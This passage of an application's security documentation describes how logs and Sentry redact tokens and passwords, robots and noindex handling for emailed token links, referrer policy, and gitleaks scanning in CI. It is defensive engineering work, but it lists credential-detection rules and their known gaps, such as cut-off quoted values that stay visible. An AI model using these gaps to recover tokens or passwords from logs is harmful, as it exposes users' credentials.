(`newPassword=...`, `token: Bearer ...`) as in JSON. Both read the names from
`src/lib/sensitive-json-keys.ts`; `CREDENTIAL_NAMES` in
`src/lib/token-bearing-url.ts` adds the ones that are not hidden as a JSON key, such
as `token`. The value ends at a space, `,`, `;` or `&` unless it is in quotes, so a
password holding one of those keeps what follows it. The name may be in quotes, as
Node prints an object and as JSON is written inside a string, and `=>` separates the
two as `=` does. A list or an object after a quoted name stays, since a reply uses one
to say what is wrong with the field. The rule goes by the name alone. "Signing
secret: not set" loses "not", and `passwordResetCount=4` loses its number.

The token remains in clear text in the email body sent to the participant or
requester, which is the only place they need it.

Sentry gets the same redaction, so an emailed link waiting for its button
(`INV-AUTH-017`) is not sent live. Every `Sentry.init` runs it over each error
event and breadcrumb (`redactTokensInText`, `redactTokensInJson`), and the shared
`beforeSendSpan` over each span's name and text attributes. The SDK then writes
the root span's name again, on the sent spans and in the envelope's header, so
`redactSentSegmentNames` redacts both as each envelope leaves.

Text that ends in JSON gets the same rules on both halves. The two rules that
otherwise blank a whole value, for an email address and for a phone-like number,
act differently on the text before the JSON. In the log and in stored messages,
only the word holding it is replaced: an officer reads a stored Xero failure for
the sentence around it. Sentry gets none of the text before the JSON when it
holds one, since the words around an address can name its owner, and none of the
line when that text holds a token or password as well. In a line that was
redacted before, phone-like numbers and secrets in keys go from the JSON too, and
Sentry gets `[REDACTED]` for the whole line when either half still holds an email
address or a phone-like number. So a bearer token before JSON that holds a
millisecond timestamp costs Sentry that line, because each event is redacted twice.
JSON that is itself the value of a credential, as in `password={...}` or `password =>
{...}`, is hidden whole, and so is a bracket that is part of one, as in
`password=abc[1]`, when it closes on the same line within 1,000 characters. The words
inside it go too. Otherwise a value ends at its closing quote and most of what is
joined on to that, or at its first space or comma, with or without a bracket. After a
credential's `"name":`, a value in double quotes goes whole, even over several lines. If
its closing quote is cut off, everything up to the next double quote goes, which may be
on a later line and take a stack trace with it, or to the end of its line when none
follows. That does not hold for a name that ends in `authorization` or `cookie`, or has a
dot in it, such as `authjs.session-token`: a value there with its closing quote cut off can
stay visible. Where a value with no closing quote, or not in quotes, ends in `Basic` or
`Bearer`, the word or quoted value after that usually goes too, from the next line if
need be. After a value that has its closing quote, that word stays. In a line whose
quotes are broken, a value or part of one can stay visible. After a colon, JSON standing
alone is a provider's reply about that name, and it stays.

### Operator checklist

When reviewing observability dashboards or proxy access logs that are
exported outside of the application process, confirm that the source
also redacts these token-bearing path segments. The application-level
redaction does not protect logs that the application does not emit.

### Search engines and token links

A token link that somebody posts in public can be found by a search engine.
Two things keep it out of the results, and they pull against each other:

- **`noindex` on the page** (`robots: { index: false, follow: false }` in its
  metadata) tells a crawler not to list it. A crawler only sees that if it
  fetches the page.
- **`Disallow` in `robots.txt`** (`src/app/robots.ts`) stops a crawler fetching
  the page. It does not stop the bare address being listed from a link found
  elsewhere, and it hides the page's `noindex`.

Token pages say `noindex`. We normally let crawlers fetch them, but keep
pages that require a session off limits:

| Page | Says `noindex` | Crawler may fetch | Why |
| --- | --- | --- | --- |
| `/reset-password?token=…` | Yes | Yes | The form spends the token only when it is submitted. |
| `/pay/<token>` | Yes | Yes | On the plain emailed link, starting payment takes a click. The GET under `/api/` marks a link used only if the booking is already paid or completed. |
| `/family-invite/<token>` | Yes | Yes | The signed-out view shows the invited email address. Opening the link does not claim the invitation. |
| `/chores/<token>` | Yes | Yes | The guest roster is read-only. Fetching it lets crawlers see `noindex`. |
| `/membership-cancellation/<token>`, `/nominations/<token>` | Yes | **No** | Signed-out visitors get a login redirect, not the page with `noindex`. |
| `/login/magic?token=…` | Yes | Yes | "Sign me in" uses the link; loading the page does not. `/login` itself stays disallowed. |
| `/register` | In metadata only | Yes | It carries no token and answers with a redirect to `/join/apply`, which may be a bare 307 that never sends the page's metadata, so the `noindex` is a backstop, not a promise. Allowing the fetch is what lets a crawler follow the redirect rather than list the old address. |
| `/verify-email?token=…`, `/confirm-email-change?token=…` | Yes | Yes | A button POSTs the token. The GET under `/api/auth/` only redirects to the page. |
| `/booking-requests/verify/<token>`, `/booking-requests/respond/<token>`, `/school-bookings/confirm/<token>`, `/lodge-maintenance/<token>`, `/join/verify/<token>` | Yes | Yes | Loading the page only reads; a button does the rest. |

The emailed payment link has no Stripe return parameters. A URL with a
`payment_intent` and a `redirect_status` of `succeeded` or `processing` can
trigger a payment check on load. If the booking is not already paid, that
check can POST to the payment-intent API and create an intent without a click.
`Disallow: /api/` covers that request, not the return page.

`src/app/__tests__/robots.test.ts` reads every page and layout under `src/app`
and fails when a page that says `noindex` is disallowed, unless it requires
sign-in or is on the list of pages that spend a token on load. That list is
empty. A person keeps it, so anyone adding a token page reads what the page and
its imports do on load. The test adds one tripwire, and it works one way only: a
`noindex` page whose own page file sets `location` or `location.href`, or
calls `location.assign`, `location.replace`, `router.push` or `router.replace`,
with an address under `/api/` written out, must be on the list. It does not see
`fetch`, a sign-in call, an address built elsewhere, or a component the page
imports, so passing it is not proof that a page spends nothing.

Mail scanners and link previews open emailed links too, and do not read
`robots.txt`. So the email verification, email change, booking request and
sign-in links do nothing until their button is pressed (`INV-AUTH-017`):
`src/app/__tests__/email-link-click-to-spend.test.tsx` mounts each page and
`src/lib/__tests__/email-link-token-spend.test.ts` checks each endpoint. A
scanner that presses buttons could still spend a link.

`src/app/__tests__/token-link-pages-noindex.test.ts` finds each page from
`TOKEN_LINK_PATHS` in `src/lib/email-token-links.ts`. Only the signed calendar
file under `/api/booking-calendar/` is not a page. For each page and `/register`,
the test checks the page first, then its layouts from nearest to outermost.
The first `robots` declaration must say `noindex, nofollow` for all crawlers:
a nearer declaration replaces the whole setting rather than adding to it.
The test rejects dynamic or indirect metadata it cannot verify.

Disallowed links can still appear as bare addresses. Email verification and
email change tokens are single-use and expire (`EMAIL_VERIFICATION_TTL_MS`
and `EMAIL_CHANGE_TTL_MS` in `src/lib/verification-tokens.ts`).

`Referrer-Policy: strict-origin-when-cross-origin` is set on every page
(`src/lib/csp.ts`), so a link from one of these pages to another site sends
the origin only, never the token. The four pages that wait for a button also
render `NoReferrerMeta`, which stops their own later requests sending it. Files
the browser asks for before it reads that tag still do; the log filter and
Sentry redact it there.

## Secret scanning in CI (#5673)

What the required `Secret scan (gitleaks)` gate and the weekly sweep scan, on
which event, and the commands that reproduce each scope locally, live in the
root [`SECURITY.md`](../SECURITY.md#the-scheduled-sweep-is-a-different-job-with-a-different-remit),
beside the other CI gates, so they have one home.

In short: a pull request's run scans the commits that pull request adds, never
the history of `main` again, and fails or falls back to the head's whole
history when that range cannot be worked out
(`scripts/ci/gitleaks-pr-range.sh`); every push scans the whole history of
`main`; the weekly sweep scans every branch. Every event also scans the
checked-out tree.
